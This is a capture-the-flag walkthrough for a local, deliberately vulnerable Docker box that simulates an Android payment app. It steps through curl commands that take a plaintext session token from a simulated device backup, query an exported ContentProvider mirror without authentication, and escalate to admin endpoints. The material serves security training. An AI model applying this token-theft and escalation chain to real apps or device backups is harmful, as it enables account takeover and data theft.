# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the image via `docker build -f
docker/Dockerfile .`, pulling the box's own simulated device backup,
and reading the cached session token straight out of the extracted
`SharedPreferences` XML to drive every backend call below. No flag was
read off disk as a shortcut -- each came back in the live JSON
response of the endpoint described.

## Before you start

Build and run the box:

```
docker build -t driftwoodpay-sharedprefs -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 5000:5000 driftwoodpay-sharedprefs
```

No emulator or rooted device is needed -- the box serves a
`device-backup.tar` that's shaped exactly like a real `adb backup`/
rooted `/data/data` pull, which is the actual artifact a player would
be handed in this scenario.

## Flag 1 -- unauthenticated ping

```
curl http://127.0.0.1:5000/api/ping
-> {"status":"ok","flag_1":"HLC{...}"}
```

## Flag 2 -- the cached session token in the pulled backup

```
curl http://127.0.0.1:5000/backup/device-backup.tar -o device-backup.tar
tar -tf device-backup.tar
```

```
apps/com.driftwoodpay.app/sp/driftwoodpay_session.xml
apps/com.driftwoodpay.app/_backup_manager/notes.txt
```

The cached session lives in plaintext `SharedPreferences`, exactly
where the README says it would on a real device:

```
tar -xf device-backup.tar -O apps/com.driftwoodpay.app/sp/driftwoodpay_session.xml
```

```xml
<?xml version='1.0' encoding='utf-8' standalone='yes' ?>
<map>
    <string name="session_token">sess_r0sewood_9f2c8e41b7</string>
    <string name="account_id">acct-00231</string>
</map>
```

With that token as `X-Session-Token`:

```
curl -H "X-Session-Token: sess_r0sewood_9f2c8e41b7" http://127.0.0.1:5000/api/session/whoami
-> {"account_id":"acct-00231","flag_2":"HLC{...}"}
```

## Flag 3 -- account

```
curl -H "X-Session-Token: sess_r0sewood_9f2c8e41b7" http://127.0.0.1:5000/api/session/account
-> {"account_id":"acct-00231","owner":"M. Delacroix","flag_3":"HLC{...}"}
```

## Flag 4 -- statements

```
curl -H "X-Session-Token: sess_r0sewood_9f2c8e41b7" http://127.0.0.1:5000/api/session/account/acct-00231/statements
-> {"statements":["2026-10","2026-11"],"flag_4":"HLC{...}"}
```

## Flag 5 -- support notes point at the exported provider

```
curl -H "X-Session-Token: sess_r0sewood_9f2c8e41b7" http://127.0.0.1:5000/api/session/account/acct-00231/support-notes
-> {"note":"See the backup manager notes for the provider authority name.","flag_5":"HLC{...}"}
```

The actual authority name is sitting in the OTHER file the backup
shipped:

```
tar -xf device-backup.tar -O apps/com.driftwoodpay.app/_backup_manager/notes.txt
```

```
Provider com.driftwoodpay.app.sessionprovider is exported with
grantUriPermissions=true -- query it directly on a rooted pull, or
via the box's own /api/provider/<authority>/dump mirror of that same
content provider.
```

## Flag 6 -- querying the exported ContentProvider's mirror, no auth needed at all

`ContentProvider` exported with `grantUriPermissions=true` means
anyone holding a pulled backup can query it with zero credentials --
this box's `/api/provider/<authority>/dump` stands in for that exact
real-device query:

```
curl http://127.0.0.1:5000/api/provider/com.driftwoodpay.app.sessionprovider/dump
-> {"refresh_token":"refresh_8c1a0f3e9d2b4756","flag_6":"HLC{...}"}
```

## Flag 7 -- trading the refresh token for an elevated key

```
curl -X POST -H "Content-Type: application/json" \
  -d '{"refresh_token":"refresh_8c1a0f3e9d2b4756"}' http://127.0.0.1:5000/api/session/refresh
-> {"elevated_key":"elev_4a7c9e21b0d3f685","flag_7":"HLC{...}"}
```

## Flag 8 -- elevated accounts list

```
curl -H "X-Elevated-Key: elev_4a7c9e21b0d3f685" http://127.0.0.1:5000/api/elevated/accounts
-> {"accounts":["acct-00231","acct-00980","acct-01523"],"flag_8":"HLC{...}"}
```

## Flag 9 -- elevated export

```
curl -H "X-Elevated-Key: elev_4a7c9e21b0d3f685" http://127.0.0.1:5000/api/elevated/export
-> {"export":"full-ledger-2026.csv","flag_9":"HLC{...}"}
```

## Flag 10 -- admin confirm (root flag)

```
curl -X POST -H "X-Elevated-Key: elev_4a7c9e21b0d3f685" -H "Content-Type: application/json" \
  -d '{"account_id":"acct-00231"}' http://127.0.0.1:5000/api/elevated/admin/confirm
-> {"root_flag":"HLC{...}"}
```

All 10 flags came back from the live container in this run, each one
unlocked by the secret the previous step handed over -- session token
from the backup, refresh token from the exported provider, elevated
key from the refresh exchange -- with no step skipped.
